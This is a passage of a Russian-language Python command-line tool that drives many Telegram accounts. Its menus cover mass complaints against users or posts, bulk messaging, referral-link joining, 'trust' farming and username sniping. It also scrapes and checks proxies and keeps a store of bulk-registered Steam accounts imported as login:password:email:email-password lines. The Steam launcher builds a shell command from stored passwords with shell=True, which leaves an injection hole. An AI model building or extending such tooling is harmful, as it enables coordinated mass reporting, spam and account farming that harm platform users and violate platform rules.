    if not rows:
        print("Нечего проверять.")
        return
    http_rows = [row for row in rows if row[3] in PX_HTTP_LIKE]
    skip_rows = [row for row in rows if row[3] not in PX_HTTP_LIKE]
    print(
        f"Проверка {len(http_rows)} прокси -> {target} [{method}] "
        f"(concurrency={concurrency})"
    )
    if skip_rows:
        print(f"Пропущено (не HTTP/SOCKS): {len(skip_rows)}")
        for row in skip_rows:
            await px_update_check(row[0], False, None, None, target, method, None)
    if not http_rows:
        return

    semaphore = asyncio.Semaphore(concurrency)
    done = 0
    alive_count = 0

    def progress(is_alive, proxy, latency, code, exit_ip, error):
        nonlocal done, alive_count
        done += 1
        if is_alive:
            alive_count += 1
        mark = "OK " if is_alive else "-- "
        latency_s = f"{latency:6.1f}ms" if latency is not None else "      -"
        code_s = str(code) if code is not None else "-"
        ip_s = exit_ip or "-"
        host = f"{proxy[1]}:{proxy[2]}[{proxy[3]}]"
        print(
            f"\r{done}/{len(http_rows)} | alive: {alive_count} | {mark} "
            f"{host:<30} {latency_s} {code_s:<4} exit:{ip_s:<16}",
            end="", flush=True,
        )

    tasks = [
        px_check_one(
            semaphore, row, target, method, progress=progress
        )
        for row in http_rows
    ]
    await asyncio.gather(*tasks)
    print(f"\n\nГотово. Живых: {alive_count} из {done}")


async def px_cmd_list(alive, protocol, limit) -> None:
    alive_filter = None
    if alive == "alive":
        alive_filter = True
    elif alive == "dead":
        alive_filter = False
    items = await px_list_proxies(
        alive=alive_filter, protocol=protocol, limit=limit
    )
    if not items:
        print("Пусто.")
        return
    print(
        f"{'HOST:PORT':<26}{'PROTO':<9}{'ALIVE':<7}{'CODE':<6}"
        f"{'LAT':<10}{'EXIT_IP':<18}{'TARGET':<26}{'CHECKED'}"
    )
    for item in items:
        alive_s = (
            "yes" if item["alive"] == 1
            else ("no" if item["alive"] == 0 else "-")
        )
        latency = (
            f"{item['latency_ms']:.0f}ms" if item["latency_ms"] else "-"
        )
        host = f"{item['ip']}:{item['port']}"
        print(
            f"{host[:24]:<26}{item['protocol']:<9}{alive_s:<7}"
            f"{str(item['status_code'] or '-'):<6}{latency:<10}"
            f"{(item['exit_ip'] or '-')[:16]:<18}"
            f"{(item['target'] or '-')[:24]:<26}{item['checked_at'] or '-'}"
        )


async def px_cmd_export(out, alive, protocol) -> None:
    alive_filter = None
    if alive == "alive":
        alive_filter = True
    elif alive == "dead":
        alive_filter = False
    items = await px_list_proxies(
        alive=alive_filter, protocol=protocol, limit=10_000_000
    )
    with open(_resolve_path(out), "w", encoding="utf-8") as handle:
        for item in items:
            if item["raw"]:
                handle.write(item["raw"] + "\n")
            else:
                handle.write(f"{item['ip']}:{item['port']}\n")
    print(f"Экспортировано {len(items)} -> {out}")


async def px_cmd_stats() -> None:
    data = await px_stats()
    print(
        f"Всего:     {data['total']}\n"
        f"Живых:     {data['alive']}\n"
        f"Проверено: {data['checked']}"
    )
    rows = await px_list_protocols()
    if rows:
        print("\nПо протоколам:")
        for proto, count in rows:
            print(f"  {proto:<12}{count}")


def _px_pause() -> None:
    try:
        input("\n[Enter] чтобы продолжить...")
    except EOFError:
        pass


async def px_menu_sources() -> None:
    while True:
        print("\n=== Источники ===")
        rows = await px_list_sources()
        if not rows:
            print("(пусто)")
        else:
            for source_id, url, enabled in rows:
                print(
                    f"[{source_id:>3}] [{'ON ' if enabled else 'OFF'}] {url}"
                )
        print("\n1) Добавить  2) Удалить  3) Вкл/выкл  0) Назад")
        choice = ask(">").strip()
        if choice == "1":
            url = ask("URL")
            if url:
                print("Добавлено." if await px_add_source(url) else "Уже есть.")
        elif choice == "2":
            raw = ask("ID")
            if raw.isdigit():
                count = await px_delete_source(int(raw))
                print("Удалено." if count else "Не найдено.")
        elif choice == "3":
            raw = ask("ID")
            if raw.isdigit():
                count = await px_toggle_source(int(raw))
                print("Готово." if count else "Не найдено.")
        elif choice == "0":
            return


async def px_menu_check() -> None:
    print("\n=== Проверка ===")
    target = ask("Target", "https://google.com")
    method = ask("Метод GET/HEAD", "GET").upper()
    if method not in ("GET", "HEAD"):
        method = "GET"
    limit = ask_int("Лимит", 500, 1, 100000)
    concurrency = ask_int("Concurrency", 50, 1, 200)
    protocols_raw = ask("Только протоколы (через запятую, пусто=все)")
    protocols = None
    if protocols_raw:
        protocols = [
            item.strip() for item in protocols_raw.split(",") if item.strip()
        ]
    await px_cmd_check(
        target, method, limit, concurrency, False, protocols
    )
    _px_pause()


async def px_menu_list() -> None:
    print("\n=== Список ===")
    alive = ask("alive/dead/all", "alive")
    if alive not in ("alive", "dead", "all"):
        alive = "alive"
    protocol = ask("protocol (или any)", "any")
    if protocol == "any":
        protocol = None
    limit = ask_int("limit", 30, 1, 100000)
    await px_cmd_list(alive, protocol, limit)
    _px_pause()


async def px_menu_export() -> None:
    print("\n=== Экспорт ===")
    out = ask("Файл", "proxies.txt")
    alive = ask("alive/dead/all", "alive")
    if alive not in ("alive", "dead", "all"):
        alive = "alive"
    protocol = ask("protocol (или any)", "any")
    if protocol == "any":
        protocol = None
    await px_cmd_export(out, alive, protocol)
    _px_pause()


async def px_interactive_menu() -> None:
    while True:
        data = await px_stats()
        print("\n" + "=" * 55)
        print(" Proxy Manager (Pixel 6 UA)")
        print("=" * 55)
        print(
            f" всего: {data['total']} | живых: {data['alive']} | "
            f"проверено: {data['checked']}"
        )
        print("-" * 55)
        print(" 1) Собрать прокси (scrape)")
        print(" 2) Проверить прокси (check)")
        print(" 3) Список прокси (list)")
        print(" 4) Источники (sources)")
        print(" 5) Экспорт (export)")
        print(" 6) Статистика по протоколам")
        print(" 0) Выход")
        choice = ask(">").strip()
        if choice == "1":
            await px_cmd_scrape()
            _px_pause()
        elif choice == "2":
            await px_menu_check()
        elif choice == "3":
            await px_menu_list()
        elif choice == "4":
            await px_menu_sources()
        elif choice == "5":
            await px_menu_export()
        elif choice == "6":
            await px_cmd_stats()
            _px_pause()
        elif choice == "0":
            print("Пока.")
            return


async def run_proxyman() -> None:
    await px_init_db()
    await px_interactive_menu()


# ─── Steam ───────────────────────────────────────────────────


def _find_steam():
    if os.name == "nt":
        candidates = [
            r"C:\Program Files (x86)\Steam\steam.exe",
            r"C:\Program Files\Steam\steam.exe",
            os.path.expanduser("~\\AppData\\Local\\Steam\\steam.exe"),
        ]
    else:
        candidates = [
            os.path.expanduser("~/.steam/steam/steam.sh"),
            os.path.expanduser("~/.local/share/Steam/steam.sh"),
        ]
    return next((path for path in candidates if os.path.exists(path)), None)


def _load_steam_accounts():
    if not os.path.exists(STEAM_ACCOUNTS_FILE):
        return {}
    try:
        with open(STEAM_ACCOUNTS_FILE, encoding="utf-8") as handle:
            data = json.load(handle)
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _save_steam_accounts(data) -> None:
    with open(STEAM_ACCOUNTS_FILE, "w", encoding="utf-8") as handle:
        json.dump(data, handle, indent=2, ensure_ascii=False)


def _steam_region(email: str) -> str:
    email = (email or "").lower()
    if email.endswith(".ru") or "mail.ru" in email or "yandex" in email:
        return "RU"
    if email.endswith(".de") or "gmx" in email:
        return "EU"
    if email.endswith(".uk"):
        return "EU"
    if email.endswith(".br"):
        return "BR"
    if email.endswith(".cn") or "qq.com" in email:
        return "ASIA"
    return "US"


def _import_steam_file(data, path: str):
    added = skipped = errors = 0
    with open(path, encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            parts = line.strip().split(":")
            if len(parts) >= 4:
                login, password, email, email_pass = parts[:4]
                if login in data:
                    skipped += 1
                    continue
                data[login] = {
                    "password": password,
                    "email": email,
                    "email_pass": email_pass,
                    "region": _steam_region(email),
                    "steam_id": "",
                    "status": "active",
                    "comments": [],
                    "added": datetime.now().isoformat(),
                    "last_used": None,
                }
                added += 1
            elif line.strip():
                errors += 1
    return added, skipped, errors


def run_steam() -> None:
    data = _load_steam_accounts()
    steam_path = _find_steam()
    while True:
        print(f"\nSTEAM | всего {len(data)}")
        print("1. Список")
        print("2. Добавить")
        print("3. Импорт AUTOREG_*.txt")
        print("4. Войти")
        print("5. Выйти из Steam")
        print("0. Назад")
        choice = ask(">").strip()
        if choice == "0":
            return
        if choice == "1":
            if not data:
                print("Список пуст.")
            for login, acc in data.items():
                mark = "+" if acc.get("status", "active") == "active" else "-"
                print(
                    f"{mark} {login} | {acc.get('region', 'UNKNOWN')} | "
                    f"{acc.get('email', '')}"
                )
        elif choice == "2":
            login = ask("Логин")
            password = ask("Пароль")
            email = ask("Email")
            email_pass = ask("Пароль email")
            region = (
                ask("Регион (Enter=авто)").upper() or _steam_region(email)
            )
            if login in data:
                print("Уже есть")
            else:
                data[login] = {
                    "password": password,
                    "email": email,
                    "email_pass": email_pass,
                    "region": region,
                    "steam_id": "",
                    "status": "active",
                    "comments": [],
                    "added": datetime.now().isoformat(),
                    "last_used": None,
                }
                _save_steam_accounts(data)
                print("Добавлено")
        elif choice == "3":
            files = sorted(glob_mod.glob(os.path.join(BASE_DIR, "AUTOREG_*.txt")))
            if not files:
                print("AUTOREG_*.txt не найдены.")
            total_added = 0
            for path in files:
                added, skipped, errors = _import_steam_file(data, path)
                total_added += added
                print(
                    f"  {os.path.basename(path)}: +{added} / "
                    f"пропущено {skipped} / ошибок {errors}"
                )
            _save_steam_accounts(data)
            print(f"ИТОГО: +{total_added}")
        elif choice == "4":
            login = ask("Логин")
            acc = data.get(login)
            if not acc:
                print("Не найден")
                continue
            if not steam_path:
                print("Steam не найден")
                continue
            try:
                if os.name == "nt":
                    subprocess.Popen(
                        f'"{steam_path}" -login {acc.get("login", login)} '
                        f'{acc.get("password", "")} -noreactlogin',
                        shell=True,
                    )
                else:
                    subprocess.Popen(
                        [
                            steam_path,
                            "-login",
                            login,
                            acc.get("password", ""),
                            "-noreactlogin",
                        ],
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                    )
                acc["last_used"] = datetime.now().isoformat()
                _save_steam_accounts(data)
                print("Запущен")
            except Exception as exc:
                print(f"Ошибка: {exc}")
        elif choice == "5":
            if not steam_path:
                print("Steam не найден")
                continue
            try:
                subprocess.Popen(
                    [steam_path, "-shutdown"],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                )
                print("Steam закрыт")
            except Exception as exc:
                print(f"Ошибка: {exc}")
        else:
            print("Неверный выбор.")


# ─── добавить аккаунт ────────────────────────────────────────


async def run_add_account(accounts):
    ensure_sessions_dir()
    name = ask("Имя файла сессии (например: acc1)")
    if not name:
        return
    if name.endswith(".session"):
        name = name[:-len(".session")]
    if (
        not name
        or name in (".", "..")
        or "/" in name
        or "\\" in name
    ):
        print("Недопустимое имя сессии.")
        return

    api_id_raw = ask(f"API ID (Enter = {DEFAULT_API_ID})")
    api_id = int(api_id_raw) if api_id_raw.isdigit() else DEFAULT_API_ID
    api_hash = ask("API Hash (Enter = по умолчанию)") or DEFAULT_API_HASH
    path = os.path.join(SESSIONS_DIR, name)

    app = Client(path, api_id=api_id, api_hash=api_hash, no_updates=True)
    try:
        await app.start()
        me = await app.get_me()
        app.me = me
        app.session_file_path = path + ".session"
        accounts.append(app)
        print(f"УСПЕХ: {me.first_name} (+{me.phone_number})")
    except Exception as exc:
        print(f"ОШИБКА: {exc}")
        try:
            await app.stop()
        except Exception:
            pass


# ─── управление тг функциями ─────────────────────────────────


TG_FUNCTIONS_MENU = [
    ("1", "Отправка сообщения", run_send),
    ("2", "Переход по реф. ссылкам", run_join),
    ("3", "Изменение профилей", run_profile),
    ("4", "Завершение чужих сессий", run_terminate),
    ("5", "Подарки Telegram Stars", run_gift),
    ("6", "Подбор юзернеймов", run_username_picker),
    ("7", "Траст аккаунта", run_trust),
    ("8", "Прокси-менеджер", lambda apps: run_proxyman()),
    ("9", "Проверка сессий", lambda apps: run_session_check(apps)),
]


async def run_tg_functions(accounts) -> None:
    while True:
        clear()
        print("=" * 55)
        print(" УПРАВЛЕНИЕ ТГ ФУНКЦИЯМИ")
        print("=" * 55)
        for code, label, _ in TG_FUNCTIONS_MENU:
            print(f" [{code}] {label}")
        print(" [0] Назад")
        print("")
        choice = ask("Выберите действие").strip()
        if choice in ("0", ""):
            return

        entry = next(
            (item for item in TG_FUNCTIONS_MENU if item[0] == choice),
            None,
        )
        if not entry:
            print("Неверный выбор")
            try:
                input("Enter для продолжения...")
            except EOFError:
                return
            continue

        try:
            result = entry[2](accounts)
            if asyncio.iscoroutine(result):
                await result
        except KeyboardInterrupt:
            return
        except Exception as exc:
            print(f"Ошибка: {exc}")
        try:
            input("Enter для продолжения...")
        except EOFError:
            return


# ─── меню ────────────────────────────────────────────────────


MENU = [
    ("1", "Жалобы (BestReport + жалоба на пост)", run_reports),
    ("2", "Управление ТГ функциями", run_tg_functions),
    ("3", "Steam-аккаунты", lambda apps: run_steam()),
    ("4", "Добавить аккаунт", run_add_account),
]


def _draw(accounts) -> None:
    clear()
    print(BANNER)
    print(f"Активных аккаунтов: {len(accounts)}\n")
    for code, label, _ in MENU:
        print(f"[{code}] {label}")
    print("[0] Выход\n")


async def _menu():
    ensure_sessions_dir()
    accounts = await load_accounts()

    while True:
        _draw(accounts)
        choice = ask("Выберите действие").strip()
        if choice == "0":
            break

        entry = next((item for item in MENU if item[0] == choice), None)
        if not entry:
            print("Неверный выбор")
            try:
                input("Enter для продолжения...")
            except EOFError:
                break
            continue

        try:
            result = entry[2](accounts)
            if asyncio.iscoroutine(result):
                await result
        except KeyboardInterrupt:
            break
        except Exception as exc:
            print(f"Ошибка: {exc}")
        try:
            input("Enter для продолжения...")
        except EOFError:
            break

    for app in accounts:
        try:
            await app.stop()
        except Exception:
            pass


def run() -> None:
    try:
        asyncio.run(_menu())
    except (KeyboardInterrupt, SystemExit):
        pass


if __name__ == "__main__":
    run()
